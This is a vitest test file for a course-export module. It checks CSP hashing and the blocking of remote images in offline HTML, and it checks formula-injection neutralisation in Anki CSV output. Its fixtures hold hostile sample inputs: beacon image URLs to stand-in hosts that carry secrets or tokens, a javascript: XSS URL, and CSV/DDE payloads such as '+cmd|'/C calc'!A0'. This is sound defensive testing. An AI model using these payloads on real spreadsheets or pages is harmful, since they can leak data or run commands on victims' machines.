import { createHash } from 'node:crypto'
import { describe, expect, it } from 'vitest'
import {
  buildCourseExportArtifact,
  exportCourseAnkiCsv,
  exportCourseMarkdown,
  exportCourseOfflineHtml,
  type CourseStudyCard,
} from '../src/export.ts'
import { createInitialCourseState } from '../src/state-machine.ts'
import type { CourseState } from '../src/types.ts'

const SAMPLE_DATA_PNG =
  'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII='

/** Parse one RFC 4180 CSV line into unquoted field strings. */
function parseCsvRow(line: string): string[] {
  const fields: string[] = []
  let i = 0
  while (i < line.length) {
    if (line[i] === '"') {
      let value = ''
      i += 1
      while (i < line.length) {
        if (line[i] === '"' && line[i + 1] === '"') {
          value += '"'
          i += 2
        } else if (line[i] === '"') {
          i += 1
          break
        } else {
          value += line[i] ?? ''
          i += 1
        }
      }
      fields.push(value)
      if (line[i] === ',') i += 1
    } else {
      const nextComma = line.indexOf(',', i)
      if (nextComma < 0) {
        fields.push(line.slice(i))
        break
      }
      fields.push(line.slice(i, nextComma))
      i = nextComma + 1
    }
  }
  return fields
}

function makeCourseWithMediaAndFormulas(): CourseState {
  const base = createInitialCourseState('Summary with ![beacon](https://evil.example/sum.gif?u=secret)')
  return {
    ...base,
    phase: 'TEACHING',
    outline: {
      courseId: 'c-sec-1',
      title: 'Security & Algebra',
      topic: 'Security & Algebra',
      beatsCount: 1,
      verifiedArtifacts: [],
    },
    stage: {
      layout: 'focus',
      activeModuleIds: ['canvas-sec'],
      moduleOrder: ['canvas-sec', 'src-remote', 'src-local'],
      modules: {
        'canvas-sec': {
          kind: 'canvas',
          moduleId: 'canvas-sec',
          beatId: 'b1',
          title: 'Visual Notes',
          markdown: [
            'Safe inline data image:',
            `![safe-diagram](${SAMPLE_DATA_PNG})`,
            'Remote tracking pixel:',
            '![pixel](https://tracker.example/p.gif?tok=123 "title")',
            'Angle-bracket remote image:',
            '![angle](<http://insecure.example/img.png>)',
            'Unsafe blob and script schemes:',
            '![blob-pic](blob:https://app.local/1234)',
            '![xss-pic](javascript:alert(1))',
          ].join('\n'),
          blocks: [
            {
              blockId: 'blk-remote',
              kind: 'prose',
              title: 'Remote Block',
              content: 'Check ![inline-remote](https://cdn.example/photo.jpg) inside block.',
              imageUrl: 'https://evil.example/block-cover.png?leak=1',
              imageAlt: 'Remote Cover',
              annotations: [
                { term: '=HYPERLINK("http://evil")', note: '+cmd|\'/C calc\'!A0', tag: '=evil_tag' },
                { term: '-2+3', note: '@SUM(1+1)', tag: '+plus;semi' },
                { term: '\t=TAB', note: '\r=CR', tag: '\t-dash_tag' },
              ],
            },
            {
              blockId: 'blk-data',
              kind: 'prose',
              title: 'Embedded Block',
              content: 'Safe embedded block.',
              imageUrl: SAMPLE_DATA_PNG,
              imageAlt: 'Local Diagram',
            },
          ],
          highlightedBlockId: null,
          revision: 1,
        },
        'src-remote': {
          kind: 'source',
          moduleId: 'src-remote',
          beatId: 'b2',
          title: 'Remote Figure',
          sourceKind: 'image',
          uri: 'https://evil.example/source-figure.png',
          revision: 1,
        },
        'src-local': {
          kind: 'source',
          moduleId: 'src-local',
          beatId: 'b3',
          title: 'Embedded Figure',
          sourceKind: 'image',
          uri: SAMPLE_DATA_PNG,
          revision: 1,
        },
      },
    },
  }
}

describe('Offline HTML export CSP and zero-network image security (M3)', () => {
  it('emits a strict CSP header whose script-src SHA-256 hash matches the actual emitted inline script bytes', () => {
    interface OfflineCase {
      readonly name: string
      readonly state: CourseState
      readonly lang?: string
      readonly extra?: readonly CourseStudyCard[]
    }
    const cases: readonly OfflineCase[] = [
      { name: 'empty-en', state: createInitialCourseState(), lang: 'en' },
      { name: 'rich-en', state: makeCourseWithMediaAndFormulas(), lang: 'en' },
      {
        name: 'cjk-utf8',
        state: makeCourseWithMediaAndFormulas(),
        lang: 'zh',
        extra: [
          {
            id: 'utf8-card',
            front: '勾股定理 $a^2 + b^2 = c^2$',
            back: '直角三角形斜边平方等于两直角边平方和 ![rem](https://evil.example/fc.png)',
            reading: 'gōu gǔ dìng lǐ',
            tags: ['几何', '=bad_tag'],
          },
        ],
      },
    ]

    const hashes = new Set<string>()
    for (const tc of cases) {
      const html = exportCourseOfflineHtml(tc.state, tc.lang, tc.extra)
      const cspMatch = /<meta http-equiv="Content-Security-Policy" content="([^"]+)">/.exec(html)
      expect(cspMatch, tc.name).not.toBeNull()
      const csp = cspMatch?.[1] ?? ''
      expect(csp, tc.name).toMatch(
        /^default-src 'none'; img-src data:; style-src 'unsafe-inline'; script-src 'sha256-[A-Za-z0-9+/]+=*'$/,
      )

      const hashMatch = /script-src 'sha256-([^']+)'/.exec(csp)
      const emittedHash = hashMatch?.[1] ?? ''

      const scriptMatches = [...html.matchAll(/<script>([\s\S]*?)<\/script>/g)]
      expect(scriptMatches, tc.name).toHaveLength(1)
      const scriptBody = scriptMatches[0]?.[1] ?? ''
      const expectedHash = createHash('sha256').update(scriptBody, 'utf8').digest('base64')
      expect(emittedHash, tc.name).toBe(expectedHash)
      hashes.add(emittedHash)
    }

    // Distinct script payloads produce distinct SHA-256 hashes (not hardcoded).
    expect(hashes.size).toBe(cases.length)
  })

  it('blocks remote http(s), blob, and javascript images from offline HTML <img> tags while preserving data:image/*', () => {
    const state = makeCourseWithMediaAndFormulas()
    const html = exportCourseOfflineHtml(state, 'en', [
      {
        id: 'fc-remote',
        front: 'Card ![fc-beacon](https://evil.example/card-front.png)',
        back: 'Back ![fc-safe](' + SAMPLE_DATA_PNG + ')',
        tags: ['course'],
      },
    ])

    // Every emitted <img ...> in the entire HTML (and serialized flashcard HTML) must strictly use data:image/.
    const imgSrcs = [...html.matchAll(/<img\b[^>]*\bsrc="([^"]*)"/gi)].map(m => m[1] ?? '')
    expect(imgSrcs.length).toBeGreaterThanOrEqual(3)
    for (const src of imgSrcs) {
      expect(src).toMatch(/^data:image\//i)
    }

    // No http(s)://, blob:, or javascript: URL may appear inside any <img src=...>, even inside JSON-escaped card HTML.
    expect(html).not.toMatch(/<img\b[^>]*https?:\/\//i)
    expect(html).not.toMatch(/\\u003cimg\b[^>]*https?:\/\//i)
    expect(html).not.toMatch(/<img\b[^>]*blob:/i)
    expect(html).not.toMatch(/<img\b[^>]*javascript:/i)

    // Remote image URLs are converted to non-fetching text placeholders.
    expect(html).toContain('data-remote-image-omitted="true"')
    expect(html).toContain('Remote Cover')
    expect(html).toContain('https://evil.example/block-cover.png?leak=1')
    expect(html).toContain('https://evil.example/source-figure.png')
    expect(html).toContain('https://tracker.example/p.gif?tok=123')
    expect(html).toContain('http://insecure.example/img.png')
    expect(html).not.toContain('javascript:alert(1)')

    // Markdown export still retains safe markdown image syntax so in-app Notes can offer click-to-load.
    const md = exportCourseMarkdown(state, 'en')
    expect(md).toContain('![Remote Cover](https://evil.example/block-cover.png?leak=1)')
    expect(md).toContain(`![Local Diagram](${SAMPLE_DATA_PNG})`)
  })
})

describe('Anki CSV formula injection and semicolon-locale hardening (L1)', () => {
  it('quotes every CSV field unconditionally and neutralizes formula triggers across front, back, and tags', () => {
    const state = makeCourseWithMediaAndFormulas()
    const extraCards: readonly CourseStudyCard[] = [
      {
        id: 'lead-tag',
        front: 'Normal prompt; with semicolon',
        back: 'Normal answer; with ; semicolons',
        tags: ['=CMD|\' /C calc\'!A0', '+SUM(1,2)', '-1+2', '@IMPORTXML', '\t=TABTAG', '\r+CRTAG', 'semi;tag'],
      },
    ]

    const artifact = buildCourseExportArtifact(state, 'anki_csv', 'en', extraCards)
    const csv = exportCourseAnkiCsv(state, extraCards)
    expect(artifact.content).toBe(csv)
    expect(csv.startsWith('\uFEFF#separator:comma\n#html:true\n#tags column:3\n')).toBe(true)

    const dataLines = csv.slice(1).trim().split('\n').slice(3)
    expect(dataLines.length).toBeGreaterThanOrEqual(4)

    for (const line of dataLines) {
      // Every column in every data row must be RFC 4180 double-quoted to prevent semicolon-locale splitting.
      expect(line.startsWith('"')).toBe(true)
      expect(line.endsWith('"')).toBe(true)
      const fields = parseCsvRow(line)
      expect(fields).toHaveLength(3)

      for (const field of fields) {
        expect(field).not.toMatch(/^[=+\-@\t\r]/)
      }
      const tagsField = fields[2] ?? ''
      expect(tagsField).not.toContain(';')
      for (const tag of tagsField.split(' ').filter(Boolean)) {
        expect(tag).not.toMatch(/^[=+\-@\t\r]/)
      }
    }

    // Specific formula-neutralized encodings are preserved and sanitized.
    expect(csv).toContain('"&#61;HYPERLINK(&quot;http://evil&quot;)"')
    expect(csv).toContain('"&#43;cmd|&#39;/C calc&#39;!A0"')
    expect(csv).toContain('"&#45;2+3"')
    expect(csv).toContain('"&#64;SUM(1+1)"')
    expect(csv).toContain("'=evil_tag")
    expect(csv).toContain("'+plus_semi")
    expect(csv).toContain("'-dash_tag")
    expect(csv).toContain("'=CMD|'_/C_calc'!A0")
    expect(csv).toContain('semi_tag')
  })
})
